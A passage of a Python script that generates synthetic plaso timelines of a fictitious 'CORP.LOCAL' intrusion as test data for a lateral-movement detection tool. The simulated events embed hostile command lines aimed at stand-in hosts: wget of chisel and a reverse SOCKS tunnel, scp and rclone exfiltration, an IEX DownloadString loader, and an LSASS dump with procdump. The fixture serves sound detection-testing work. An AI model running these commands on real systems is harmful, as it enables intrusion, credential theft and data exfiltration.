#!/usr/bin/env python3
"""Synthetic plaso timelines for LateralTrace tests.

Builds one fictitious intrusion ("CORP.LOCAL", 2026-03-14 UTC) across five hosts,
each written in a different plaso output format, exactly as psort / log2timeline
would render the records:

  WS01_dynamic.csv   psort -o dynamic        (Windows workstation, RDP entry point)
  FS01_dynamic.csv   psort -o dynamic        (file server, PsExec target)
  DC01.plaso         plaso SQLite storage    (domain controller, WinRM target)
  WS02.jsonl         psort -o json_line      (second workstation, RDP + TeamViewer)
  LNX01_l2tcsv.csv   psort -o l2tcsv         (Linux server, SSH brute force)

Scenario (every step is something verify_report.py expects to be found):
  00:50  203.0.113.45 brute-forces SSH on LNX01, logs in as www-admin, runs chisel,
         copies a database out with scp
  01:10  203.0.113.45 password-sprays RDP/NTLM on WS01 (6 accounts, 40 failures)
  01:31  RDP logon to WS01 as CORP\\svc_backup (NLA type 3 + type 10, 1149, LSM, 4672)
  01:36  discovery (whoami, net group, nltest), procdump of LSASS (4688 + Sysmon 10)
  01:47  PsExec WS01 -> FS01 (4648, ADMIN$ write, svcctl, 7045 PSEXESVC, prefetch)
  02:04  RDP WS01 -> WS02 (4648 mstsc, client MRU, RDPClient 1024, 4624 type 10 on WS02)
  02:12  Kerberoasting from WS01 (4 RC4 service tickets on DC01)
  02:20  WinRM FS01 -> DC01 as CORP\\da_admin (wsmprovhost, 4104)
  02:31  helpdesk_tmp created and added to Domain Admins, scheduled task with -enc
  02:40  TeamViewer incoming session on WS02, 02:50 rclone exfiltration from WS02
  02:45  DCSync by da_admin, 03:02 Security log cleared on DC01

Benign noise (machine-account logons, service logons, file-system rows) is mixed in;
use --noise N to scale it up for performance tests.
"""
import argparse
import datetime as dt
import json
import os
import random
import re
import sqlite3
import struct
import zlib

import evtx_writer as ew

SEC = "Microsoft-Windows-Security-Auditing"
SCM = "Service Control Manager"
LSM = "Microsoft-Windows-TerminalServices-LocalSessionManager"
RCM = "Microsoft-Windows-TerminalServices-RemoteConnectionManager"
CORE = "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS"
RDPC = "Microsoft-Windows-TerminalServices-ClientActiveXCore"
WINRM = "Microsoft-Windows-WinRM"
PSH = "Microsoft-Windows-PowerShell"
EVL = "Microsoft-Windows-Eventlog"
SYSMON = "Microsoft-Windows-Sysmon"
SMBC = "Microsoft-Windows-SMBClient"

GUIDS = {
    SEC: "{54849625-5478-4994-a5ba-3e3b0328c30d}", SCM: "{555908d1-a6d7-4695-8e1e-26931d2012f4}",
    LSM: "{5d896912-022d-40aa-a3a8-4fa5515c76d7}", RCM: "{c76baa63-ae81-421c-b425-340b4b24157f}",
    CORE: "{1139c61b-b549-4251-8ed3-27250a1edec8}", RDPC: "{28aa95bb-d444-4719-a36f-40462168127e}",
    WINRM: "{a7975c8f-ac13-49f1-87da-5a984a4ab417}", PSH: "{a0c1853b-5c40-4b15-8766-3cf1c58f985a}",
    EVL: "{fc65ddd8-d6ef-4962-83d5-6e5cfe9ce148}", SYSMON: "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}",
    SMBC: "{988c59c5-0a1c-45b6-a555-0c62276e327d}",
}
CHANNEL_FILE = {
    SEC: "Security.evtx", SCM: "System.evtx", EVL: "Security.evtx",
    LSM: "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx",
    RCM: "Microsoft-Windows-TerminalServices-RemoteConnectionManager%4Operational.evtx",
    CORE: "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS%4Operational.evtx",
    RDPC: "Microsoft-Windows-TerminalServices-RDPClient%4Operational.evtx",
    WINRM: "Microsoft-Windows-WinRM%4Operational.evtx",
    PSH: "Microsoft-Windows-PowerShell%4Operational.evtx",
    SYSMON: "Microsoft-Windows-Sysmon%4Operational.evtx",
    SMBC: "Microsoft-Windows-SMBClient%4Connectivity.evtx",
}

# Positional EventData order (as rendered by plaso's "Strings: [...]")
T = {
    (SEC, 4624): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId TargetUserSid TargetUserName TargetDomainName TargetLogonId LogonType LogonProcessName AuthenticationPackageName WorkstationName LogonGuid TransmittedServices LmPackageName KeyLength ProcessId ProcessName IpAddress IpPort ImpersonationLevel RestrictedAdminMode TargetOutboundUserName TargetOutboundDomainName VirtualAccount TargetLinkedLogonId ElevatedToken",
    (SEC, 4625): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId TargetUserSid TargetUserName TargetDomainName Status FailureReason SubStatus LogonType LogonProcessName AuthenticationPackageName WorkstationName TransmittedServices LmPackageName KeyLength ProcessId ProcessName IpAddress IpPort",
    (SEC, 4634): "TargetUserSid TargetUserName TargetDomainName TargetLogonId LogonType",
    (SEC, 4648): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId LogonGuid TargetUserName TargetDomainName TargetLogonGuid TargetServerName TargetInfo ProcessId ProcessName IpAddress IpPort",
    (SEC, 4672): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId PrivilegeList",
    (SEC, 4768): "TargetUserName TargetDomainName TargetSid ServiceName ServiceSid TicketOptions Status TicketEncryptionType PreAuthType IpAddress IpPort CertIssuerName CertSerialNumber CertThumbprint",
    (SEC, 4769): "TargetUserName TargetDomainName ServiceName ServiceSid TicketOptions TicketEncryptionType IpAddress IpPort Status LogonGuid TransmittedServices",
    (SEC, 4720): "TargetUserName TargetDomainName TargetSid SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId PrivilegeList SamAccountName",
    (SEC, 4728): "MemberName MemberSid TargetUserName TargetDomainName TargetSid SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId PrivilegeList",
    (SEC, 4698): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId TaskName TaskContent",
    (SEC, 5140): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId ObjectType IpAddress IpPort ShareName ShareLocalPath AccessMask AccessList",
    (SEC, 5145): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId ObjectType IpAddress IpPort ShareName ShareLocalPath RelativeTargetName AccessMask AccessList AccessReason",
    (SEC, 4688): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId NewProcessId NewProcessName TokenElevationType ProcessId CommandLine TargetUserSid TargetUserName TargetDomainName TargetLogonId ParentProcessName MandatoryLabel",
    (SEC, 4662): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId ObjectServer ObjectType ObjectName OperationType HandleId AccessList AccessMask Properties AdditionalInfo AdditionalInfo2",
    (EVL, 1102): "SubjectUserSid SubjectUserName SubjectDomainName SubjectLogonId",
    (SCM, 7045): "ServiceName ImagePath ServiceType StartType AccountName",
    (LSM, 21): "User SessionID Address", (LSM, 22): "User SessionID Address", (LSM, 25): "User SessionID Address",
    (RCM, 1149): "Param1 Param2 Param3",
    (CORE, 131): "ConnType ClientIP",
    (RDPC, 1024): "Value CustomLevel Name",
    (WINRM, 6): "connection", (WINRM, 91): "resourceUri shellId",
    (PSH, 4104): "MessageNumber MessageTotal ScriptBlockText ScriptBlockId Path",
    (SMBC, 30807): "Reason ConnectionId SessionId TreeId ShareName ShareNameLength",
    (SMBC, 30808): "Reason ConnectionId SessionId TreeId ShareName ShareNameLength",
    (SYSMON, 10): "RuleName UtcTime SourceProcessGUID SourceProcessId SourceThreadId SourceImage TargetProcessGUID TargetProcessId TargetImage GrantedAccess CallTrace SourceUser TargetUser",
}
MSG = {4624: "An account was successfully logged on.", 4625: "An account failed to log on.", 4648: "A logon was attempted using explicit credentials.", 4672: "Special privileges assigned to new logon.",
       4688: "A new process has been created.", 5140: "A network share object was accessed.", 5145: "A network share object was checked to see whether client can be granted desired access.",
       7045: "A service was installed in the system.", 1102: "The audit log was cleared.", 4769: "A Kerberos service ticket was requested.", 4768: "A Kerberos authentication ticket (TGT) was requested.",
       4720: "A user account was created.", 4728: "A member was added to a security-enabled global group.", 4698: "A scheduled task was created.", 4662: "An operation was performed on an object.", 4634: "An account was logged off."}

DOM = "CORP"
SIDB = "S-1-5-21-3623811015-3361044348-30300820"
ATTACKER = "203.0.113.45"
DROP = "198.51.100.7"
IPS = {"WS01": "10.10.1.21", "WS02": "10.10.1.22", "FS01": "10.10.1.30", "DC01": "10.10.1.10", "LNX01": "10.10.1.50"}
FQDN = {h: h + ".corp.local" for h in IPS}
BASE = dt.datetime(2026, 3, 14, 0, 0, 0, tzinfo=dt.timezone.utc)


def at(hh, mm, ss=0, us=0):
    return BASE + dt.timedelta(hours=hh, minutes=mm, seconds=ss, microseconds=us)


class Host:
    def __init__(self, name):
        self.name = name
        self.rows = []  # (datetime, kind, payload)
        self.rec = 1000

    def evt(self, when, prov, eid, fields, desc="Creation Time"):
        order = T.get((prov, eid))
        names = order.split() if order else list(fields)
        strings = [str(fields.get(k, "-")) for k in names]
        self.rec += 1
        self.rows.append((when, "evtx", dict(prov=prov, eid=eid, strings=strings, names=names, computer=FQDN.get(self.name, self.name), record=self.rec, desc=desc)))

    def art(self, when, **kw):
        self.rows.append((when, "art", kw))


def logon(h, when, user, ltype, ip, ws, lid, auth="NTLM", proc="NtLmSsp ", pname="-", klen="0", dom=DOM, rid=1105):
    h.evt(when, SEC, 4624, dict(SubjectUserSid="S-1-0-0" if ltype == 3 else "S-1-5-18", SubjectUserName="-" if ltype == 3 else h.name + "$", SubjectDomainName="-" if ltype == 3 else DOM,
                                SubjectLogonId="0x0" if ltype == 3 else "0x3e7", TargetUserSid=f"{SIDB}-{rid}", TargetUserName=user, TargetDomainName=dom, TargetLogonId=lid, LogonType=ltype,
                                LogonProcessName=proc, AuthenticationPackageName=auth, WorkstationName=ws, LogonGuid="{00000000-0000-0000-0000-000000000000}", LmPackageName="NTLM V2" if auth == "NTLM" else "-",
                                KeyLength=klen if auth != "NTLM" else "128", ProcessId="0x0" if ltype == 3 else "0x2a4", ProcessName=pname, IpAddress=ip, IpPort="0" if ltype == 10 else str(random.randint(49152, 65000)),
                                ImpersonationLevel="%%1833", RestrictedAdminMode="-" if ltype != 10 else "%%1843", VirtualAccount="%%1843", TargetLinkedLogonId="0x0", ElevatedToken="%%1842"))


def admin(h, when, user, lid):
    h.evt(when, SEC, 4672, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName=user, SubjectDomainName=DOM, SubjectLogonId=lid,
                                PrivilegeList="SeSecurityPrivilege\n\t\t\tSeBackupPrivilege\n\t\t\tSeRestorePrivilege\n\t\t\tSeDebugPrivilege\n\t\t\tSeImpersonatePrivilege"))


def proc(h, when, user, lid, image, cmd, parent="C:\\Windows\\System32\\cmd.exe", pid=None):
    h.evt(when, SEC, 4688, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName=user, SubjectDomainName=DOM, SubjectLogonId=lid, NewProcessId=pid or hex(random.randint(0x1000, 0x2fff)),
                                NewProcessName=image, TokenElevationType="%%1936", ProcessId=hex(random.randint(0x1000, 0x2fff)), CommandLine=cmd, TargetUserSid="S-1-0-0", TargetUserName="-",
                                TargetDomainName="-", TargetLogonId="0x0", ParentProcessName=parent, MandatoryLabel="S-1-16-12288"))


def noise(h, n, start, end, rnd):
    span = (end - start).total_seconds()
    files = ["C:\\Windows\\System32\\drivers\\etc\\hosts", "C:\\Windows\\Temp\\MpCmdRun.log", "C:\\ProgramData\\Microsoft\\Windows Defender\\Scans\\mpcache.bin",
             "C:\\Windows\\SoftwareDistribution\\DataStore\\DataStore.edb", "C:\\Users\\Public\\Desktop\\desktop.ini", "C:\\Windows\\Prefetch\\SVCHOST.EXE-1234ABCD.pf"]
    for i in range(n):
        when = start + dt.timedelta(seconds=rnd.random() * span)
        k = i % 10
        if h.name == "LNX01":
            h.art(when, kind="fs", path=rnd.choice(["/var/log/syslog", "/etc/passwd", "/var/lib/dpkg/status", "/tmp/.X11-unix", "/var/cache/apt/pkgcache.bin"]),
                  desc=rnd.choice(["Content Modification Time", "Last Access Time", "Metadata Modification Time"]))
            continue
        if k < 6:
            h.art(when, kind="fs", path=rnd.choice(files), desc=rnd.choice(["Content Modification Time", "Last Access Time", "Creation Time", "Metadata Modification Time"]))
        elif k < 8:
            lid = hex(0x10000 + i)
            # machine account network logon (noise that must be ignored)
            logon(h, when, h.name + "$" if h.name != "DC01" else "WS01$", 3, IPS.get("DC01", "10.10.1.10"), "", lid, auth="Kerberos", proc="Kerberos", klen="0")
        elif k == 8:
            h.evt(when, SEC, 4624, dict(SubjectUserSid="S-1-5-18", SubjectUserName=h.name + "$", SubjectDomainName=DOM, SubjectLogonId="0x3e7", TargetUserSid="S-1-5-18", TargetUserName="SYSTEM",
                                        TargetDomainName="NT AUTHORITY", TargetLogonId="0x3e7", LogonType=5, LogonProcessName="Advapi  ", AuthenticationPackageName="Negotiate", WorkstationName="-",
                                        ProcessName="C:\\Windows\\System32\\services.exe", IpAddress="-", IpPort="-"))
        else:
            h.evt(when, SEC, 4634, dict(TargetUserSid=f"{SIDB}-1300", TargetUserName=h.name + "$", TargetDomainName=DOM, TargetLogonId=hex(0x20000 + i), LogonType=3))


# --------------------------------------------------------------------- scenario
def build(noise_n, seed):
    rnd = random.Random(seed)
    random.seed(seed)
    H = {n: Host(n) for n in ["WS01", "FS01", "DC01", "WS02", "LNX01"]}
    ws01, fs01, dc01, ws02, lnx = H["WS01"], H["FS01"], H["DC01"], H["WS02"], H["LNX01"]

    # ---- LNX01: SSH brute force, login, tunnel, exfil
    for i in range(12):
        lnx.art(at(0, 50, i * 25), kind="syslog", text=f"[sshd, pid: {2200 + i}] Failed password for root from {ATTACKER} port {40100 + i} ssh2", reporter="sshd")
    lnx.art(at(0, 56, 10), kind="syslog", text=f"[sshd, pid: 2280] Invalid user oracle from {ATTACKER} port 40990", reporter="sshd")
    lnx.art(at(0, 59, 2), kind="sshlogin", text=f"Successful login of user: www-admin from {ATTACKER}:51234 using authentication method: password ssh pid: 2290")
    lnx.art(at(0, 59, 3), kind="utmp", text=f"User: www-admin Hostname: {ATTACKER} Terminal: pts/0 PID: 2291 Terminal identifier: 808661552 Status: USER_PROCESS IP Address: {ATTACKER} Exit status: 0")
    lnx.art(at(1, 2, 40), kind="history", text=f"Command executed: wget http://{ATTACKER}/chisel -O /tmp/chisel")
    lnx.art(at(1, 2, 41), kind="history", text=f"Command executed: /tmp/chisel client {ATTACKER}:8443 R:socks")
    lnx.art(at(1, 5, 12), kind="history", text=f"Command executed: scp /var/backups/db.tar.gz ops@{DROP}:/drop/")

    # ---- WS01: password spraying then RDP
    users = ["administrator"] * 15 + ["admin"] * 5 + ["svc_backup"] * 10 + ["backup"] * 4 + ["test"] * 3 + ["guest"] * 3
    for i, u in enumerate(users):
        sub = "0xc0000064" if u in ("admin", "backup", "test") else "0xc000006a"
        ws01.evt(at(1, 10, 0) + dt.timedelta(seconds=22 * i), SEC, 4625, dict(SubjectUserSid="S-1-0-0", SubjectUserName="-", SubjectDomainName="-", SubjectLogonId="0x0", TargetUserSid="S-1-0-0",
                                                                             TargetUserName=u, TargetDomainName="", Status="0xc000006d", FailureReason="%%2313", SubStatus=sub, LogonType=3,
                                                                             LogonProcessName="NtLmSsp ", AuthenticationPackageName="NTLM", WorkstationName="KALI", LmPackageName="-", KeyLength="0",
                                                                             ProcessId="0x0", ProcessName="-", IpAddress=ATTACKER, IpPort=str(50000 + i)))
    logon(ws01, at(1, 31, 2), "svc_backup", 3, ATTACKER, "KALI", "0x5a3e00")
    ws01.evt(at(1, 31, 4), RCM, 1149, dict(Param1="svc_backup", Param2=DOM, Param3=ATTACKER))
    ws01.evt(at(1, 31, 3), CORE, 131, dict(ConnType="TCP", ClientIP=f"{ATTACKER}:51544"))
    logon(ws01, at(1, 31, 5), "svc_backup", 10, ATTACKER, "KALI", "0x5a3f12", auth="Negotiate", proc="User32 ", pname="C:\\Windows\\System32\\svchost.exe")
    admin(ws01, at(1, 31, 5, 100), "svc_backup", "0x5a3f12")
    ws01.evt(at(1, 31, 6), LSM, 21, dict(User=f"{DOM}\\svc_backup", SessionID="3", Address=ATTACKER))
    ws01.evt(at(1, 31, 7), LSM, 22, dict(User=f"{DOM}\\svc_backup", SessionID="3", Address=ATTACKER))
    L = "0x5a3f12"
    proc(ws01, at(1, 36, 0), "svc_backup", L, "C:\\Windows\\System32\\whoami.exe", "whoami /all")
    proc(ws01, at(1, 37, 0), "svc_backup", L, "C:\\Windows\\System32\\net.exe", 'net group "Domain Admins" /domain')
    proc(ws01, at(1, 38, 0), "svc_backup", L, "C:\\Windows\\System32\\nltest.exe", "nltest /dclist:corp.local")
    proc(ws01, at(1, 41, 0), "svc_backup", L, "C:\\Users\\svc_backup\\Downloads\\procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp")
    ws01.evt(at(1, 41, 1), SYSMON, 10, dict(RuleName="-", UtcTime="2026-03-14 01:41:01.120", SourceProcessGUID="{a1b2c3d4-0000-0000-0000-000000000001}", SourceProcessId="5120", SourceThreadId="5124",
                                             SourceImage="C:\\Users\\svc_backup\\Downloads\\procdump64.exe", TargetProcessGUID="{a1b2c3d4-0000-0000-0000-000000000002}", TargetProcessId="680",
                                             TargetImage="C:\\Windows\\system32\\lsass.exe", GrantedAccess="0x1fffff", CallTrace="C:\\Windows\\SYSTEM32\\ntdll.dll+9d204|UNKNOWN(00007FF6A1B2C3D4)",
                                             SourceUser=f"{DOM}\\svc_backup", TargetUser="NT AUTHORITY\\SYSTEM"))
    ws01.art(at(1, 41, 0, 500000), kind="prefetch", exe="PROCDUMP64.EXE", path="\\USERS\\SVC_BACKUP\\DOWNLOADS\\PROCDUMP64.EXE")
    proc(ws01, at(1, 47, 28), "svc_backup", L, "C:\\Users\\svc_backup\\Downloads\\PsExec64.exe", "PsExec64.exe \\\\FS01 -accepteula cmd.exe")
    ws01.evt(at(1, 47, 30), SEC, 4648, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=L, LogonGuid="{00000000-0000-0000-0000-000000000000}",
                                             TargetUserName="svc_backup", TargetDomainName=DOM, TargetLogonGuid="{00000000-0000-0000-0000-000000000000}", TargetServerName="FS01", TargetInfo="FS01",
                                             ProcessId="0x1a40", ProcessName="C:\\Users\\svc_backup\\Downloads\\PsExec64.exe", IpAddress=IPS["FS01"], IpPort="445"))
    ws01.art(at(1, 47, 29), kind="reg", key="HKEY_CURRENT_USER\\Software\\Sysinternals\\PsExec", value="EulaAccepted: [REG_DWORD_LE] 1")
    # routine mapped-drive churn on WS02 (share lost / re-established with a new connection ID each
    # time, rendered with one leading backslash as newer plaso does): one aggregated finding per day
    # and type, kept out of the movement graph
    for i in range(4):
        ws02.evt(at(0, 10 + i * 9, 0), SMBC, 30807, dict(Reason="3221225987", ConnectionId=str(27489871070597 + i * 977), SessionId="1", TreeId="22",
                                                        ShareName="\\10.10.1.30\\Public", ShareNameLength="16"))
        ws02.evt(at(0, 10 + i * 9, 5), SMBC, 30808, dict(Reason="0", ConnectionId=str(27489871070597 + i * 977), SessionId="1", TreeId="22",
                                                        ShareName="\\10.10.1.30\\Public", ShareNameLength="16"))
    fs01.art(at(0, 5, 0), kind="reg", hive="OS:C:\\Windows\\System32\\config\\SYSTEM",
             key="HKEY_LOCAL_MACHINE\\System\\ControlSet001\\Services\\Tcpip\\Parameters\\Interfaces\\{6b1f6c2e-1d2a-4c3b-9e8f-0a1b2c3d4e5f}",
             value=f"DefaultGateway: [REG_MULTI_SZ] [10.10.1.1]  DefaultGatewayMetric: [REG_MULTI_SZ] [0]  EnableDHCP: [REG_DWORD_LE] 0  IPAddress: [REG_MULTI_SZ] [{IPS['FS01']}]  "
                   "NameServer: [REG_SZ] 10.10.1.10  SubnetMask: [REG_MULTI_SZ] [255.255.255.0]")
    # configured time zones: FS01 in India, DC01 in the US Pacific zone, the others UTC
    fs01.art(at(0, 5, 1), kind="reg", hive="OS:C:\\Windows\\System32\\config\\SYSTEM",
             key="HKEY_LOCAL_MACHINE\\System\\ControlSet001\\Control\\TimeZoneInformation",
             value="ActiveTimeBias: [REG_DWORD_LE] 4294966966  Bias: [REG_DWORD_LE] 4294966966  DaylightBias: [REG_DWORD_LE] 4294967236  "
                   "DaylightName: [REG_SZ] @tzres.dll,-491  StandardName: [REG_SZ] @tzres.dll,-492  TimeZoneKeyName: [REG_SZ] India Standard Time")
    dc01.art(at(0, 5, 2), kind="reg", hive="OS:C:\\Windows\\System32\\config\\SYSTEM",
             key="HKEY_LOCAL_MACHINE\\System\\ControlSet001\\Control\\TimeZoneInformation",
             value="ActiveTimeBias: [REG_DWORD_LE] 420  Bias: [REG_DWORD_LE] 480  DaylightBias: [REG_DWORD_LE] 4294967236  "
                   "StandardName: [REG_SZ] @tzres.dll,-212  TimeZoneKeyName: [REG_SZ] Pacific Standard Time")
    ws01.art(at(1, 47, 29), kind="prefetch", exe="PSEXEC64.EXE", path="\\USERS\\SVC_BACKUP\\DOWNLOADS\\PSEXEC64.EXE")
    # RDP onwards to WS02
    proc(ws01, at(2, 4, 0), "svc_backup", L, "C:\\Windows\\System32\\mstsc.exe", "mstsc.exe /v:WS02", parent="C:\\Windows\\explorer.exe")
    ws01.evt(at(2, 4, 2), SEC, 4648, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=L, LogonGuid="{00000000-0000-0000-0000-000000000000}",
                                           TargetUserName="svc_backup", TargetDomainName=DOM, TargetLogonGuid="{00000000-0000-0000-0000-000000000000}", TargetServerName="WS02", TargetInfo="TERMSRV/WS02",
                                           ProcessId="0x1c10", ProcessName="C:\\Windows\\System32\\mstsc.exe", IpAddress=IPS["WS02"], IpPort="3389"))
    ws01.evt(at(2, 4, 1), RDPC, 1024, dict(Value="WS02", CustomLevel="Info", Name="Server Name"))
    ws01.art(at(2, 4, 3), kind="reg", key="HKEY_CURRENT_USER\\Software\\Microsoft\\Terminal Server Client\\Default", value="MRU0: [REG_SZ] WS02")
    ws01.art(at(2, 4, 3), kind="reg", key="HKEY_CURRENT_USER\\Software\\Microsoft\\Terminal Server Client\\Servers\\WS02", value="UsernameHint: [REG_SZ] CORP\\svc_backup")

    # ---- FS01: PsExec target
    F = "0x8812aa"
    logon(fs01, at(1, 47, 31), "svc_backup", 3, IPS["WS01"], "WS01", F)
    admin(fs01, at(1, 47, 31, 200), "svc_backup", F)
    fs01.evt(at(1, 47, 32), SEC, 5140, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=F, ObjectType="File", IpAddress=IPS["WS01"],
                                             IpPort="50211", ShareName="\\\\*\\ADMIN$", ShareLocalPath="\\??\\C:\\Windows", AccessMask="0x1", AccessList="%%4416"))
    fs01.evt(at(1, 47, 32, 400000), SEC, 5145, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=F, ObjectType="File", IpAddress=IPS["WS01"],
                                                     IpPort="50211", ShareName="\\\\*\\ADMIN$", ShareLocalPath="\\??\\C:\\Windows", RelativeTargetName="PSEXESVC.exe", AccessMask="0x2",
                                                     AccessList="%%4417", AccessReason="-"))
    fs01.evt(at(1, 47, 33), SEC, 5145, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=F, ObjectType="File", IpAddress=IPS["WS01"],
                                             IpPort="50212", ShareName="\\\\*\\IPC$", ShareLocalPath="", RelativeTargetName="svcctl", AccessMask="0x3", AccessList="%%4416 %%4417", AccessReason="-"))
    fs01.evt(at(1, 47, 33, 500000), SCM, 7045, dict(ServiceName="PSEXESVC", ImagePath="%SystemRoot%\\PSEXESVC.exe", ServiceType="user mode service", StartType="demand start", AccountName="LocalSystem"))
    fs01.evt(at(1, 47, 34), SEC, 5145, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=F, ObjectType="File", IpAddress=IPS["WS01"],
                                             IpPort="50213", ShareName="\\\\*\\IPC$", ShareLocalPath="", RelativeTargetName="PSEXESVC-WS01-4312-stdin", AccessMask="0x12019f", AccessList="%%4416 %%4417", AccessReason="-"))
    fs01.art(at(1, 47, 34), kind="prefetch", exe="PSEXESVC.EXE", path="\\WINDOWS\\PSEXESVC.EXE")
    proc(fs01, at(1, 47, 35), "svc_backup", F, "C:\\Windows\\System32\\cmd.exe", "cmd.exe", parent="C:\\Windows\\PSEXESVC.exe")
    proc(fs01, at(2, 19, 50), "svc_backup", F, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -c Enter-PSSession -ComputerName DC01 -Credential corp\\da_admin")
    fs01.evt(at(2, 19, 58), SEC, 4648, dict(SubjectUserSid=f"{SIDB}-1105", SubjectUserName="svc_backup", SubjectDomainName=DOM, SubjectLogonId=F, LogonGuid="{00000000-0000-0000-0000-000000000000}",
                                             TargetUserName="da_admin", TargetDomainName=DOM, TargetLogonGuid="{00000000-0000-0000-0000-000000000000}", TargetServerName="DC01.corp.local", TargetInfo="HTTP/DC01.corp.local",
                                             ProcessId="0x2210", ProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", IpAddress=IPS["DC01"], IpPort="5985"))
    fs01.evt(at(2, 20, 0), WINRM, 6, dict(connection="DC01"))

    # ---- WS02: RDP from WS01, TeamViewer, rclone
    logon(ws02, at(2, 4, 4), "svc_backup", 3, IPS["WS01"], "WS01", "0x7100aa")
    logon(ws02, at(2, 4, 6), "svc_backup", 10, IPS["WS01"], "WS01", "0x7101bc", auth="Negotiate", proc="User32 ", pname="C:\\Windows\\System32\\svchost.exe")
    ws02.evt(at(2, 4, 7), LSM, 21, dict(User=f"{DOM}\\svc_backup", SessionID="2", Address=IPS["WS01"]))
    ws02.evt(at(2, 4, 5), RCM, 1149, dict(Param1="svc_backup", Param2=DOM, Param3=IPS["WS01"]))
    ws02.art(at(2, 40, 0), kind="teamviewer", text="Source TeamViewer identifier: 1234567890 Source name: EXT-LAPTOP Local account: svc_backup Connection type: RemoteControl",
             attrs=dict(source_identifier="1234567890", source_name="EXT-LAPTOP", local_account="svc_backup", connection_type="RemoteControl"))
    proc(ws02, at(2, 50, 0), "svc_backup", "0x7101bc", "C:\\Users\\svc_backup\\AppData\\Local\\Temp\\rclone.exe", "rclone.exe copy \\\\FS01\\Finance mega:corp-loot --transfers 8")

    # ---- DC01: Kerberoast, WinRM, persistence, DCSync, log clear
    D = "0x99aa01"
    dc01.evt(at(2, 11, 50), SEC, 4768, dict(TargetUserName="svc_backup", TargetDomainName="CORP.LOCAL", TargetSid=f"{SIDB}-1105", ServiceName="krbtgt", ServiceSid=f"{SIDB}-502", TicketOptions="0x40810010",
                                             Status="0x0", TicketEncryptionType="0x12", PreAuthType="2", IpAddress="::ffff:" + IPS["WS01"], IpPort="50322"))
    for i, svc in enumerate(["MSSQLSvc-SQL01", "svc_sql", "http-intranet", "svc_web"]):
        dc01.evt(at(2, 12, 10 + i * 20), SEC, 4769, dict(TargetUserName="svc_backup@CORP.LOCAL", TargetDomainName="CORP.LOCAL", ServiceName=svc, ServiceSid=f"{SIDB}-{1200 + i}", TicketOptions="0x40810000",
                                                         TicketEncryptionType="0x17", IpAddress="::ffff:" + IPS["WS01"], IpPort=str(50400 + i), Status="0x0", LogonGuid="{00000000-0000-0000-0000-000000000000}"))
    dc01.evt(at(2, 15, 0), SEC, 4769, dict(TargetUserName="WS02$@CORP.LOCAL", TargetDomainName="CORP.LOCAL", ServiceName="DC01$", ServiceSid=f"{SIDB}-1000", TicketOptions="0x40810000",
                                            TicketEncryptionType="0x12", IpAddress="::ffff:" + IPS["WS02"], IpPort="50555", Status="0x0"))
    logon(dc01, at(2, 20, 10), "da_admin", 3, IPS["FS01"], "FS01", D, auth="Kerberos", proc="Kerberos", rid=1110)
    admin(dc01, at(2, 20, 10, 300), "da_admin", D)
    dc01.evt(at(2, 20, 11), WINRM, 91, dict(resourceUri=f"http://schemas.microsoft.com/powershell/Microsoft.PowerShell ({DOM}\\da_admin clientIP: {IPS['FS01']})", shellId="{5D2F1C1A-0000-4E4E-9A9A-000000000001}"))
    # a WinRM shell the server opened to itself (Server Manager style): local, never lateral movement
    dc01.evt(at(2, 25, 0), WINRM, 91, dict(resourceUri=f"http://schemas.microsoft.com/wbem/wsman/1/windows/shell/cmd ({DOM}\\da_admin clientIP: ::1)", shellId="{5D2F1C1A-0000-4E4E-9A9A-000000000002}"))
    proc(dc01, at(2, 20, 12), "da_admin", D, "C:\\Windows\\System32\\wsmprovhost.exe", "C:\\Windows\\system32\\wsmprovhost.exe -Embedding", parent="C:\\Windows\\System32\\svchost.exe")
    dc01.evt(at(2, 21, 0), PSH, 4104, dict(MessageNumber="1", MessageTotal="1", ScriptBlockText=f"IEX (New-Object Net.WebClient).DownloadString('http://{DROP}/a.ps1'); Get-ADGroupMember 'Domain Admins'",
                                            ScriptBlockId="{8a8b8c8d-0000-0000-0000-000000000001}", Path=""))
    dc01.evt(at(2, 31, 0), SEC, 4720, dict(TargetUserName="helpdesk_tmp", TargetDomainName=DOM, TargetSid=f"{SIDB}-1601", SubjectUserSid=f"{SIDB}-1110", SubjectUserName="da_admin",
                                            SubjectDomainName=DOM, SubjectLogonId=D, PrivilegeList="-", SamAccountName="helpdesk_tmp"))
    dc01.evt(at(2, 31, 30), SEC, 4728, dict(MemberName="CN=helpdesk_tmp,CN=Users,DC=corp,DC=local", MemberSid=f"{SIDB}-1601", TargetUserName="Domain Admins", TargetDomainName=DOM,
                                             TargetSid=f"{SIDB}-512", SubjectUserSid=f"{SIDB}-1110", SubjectUserName="da_admin", SubjectDomainName=DOM, SubjectLogonId=D, PrivilegeList="-"))
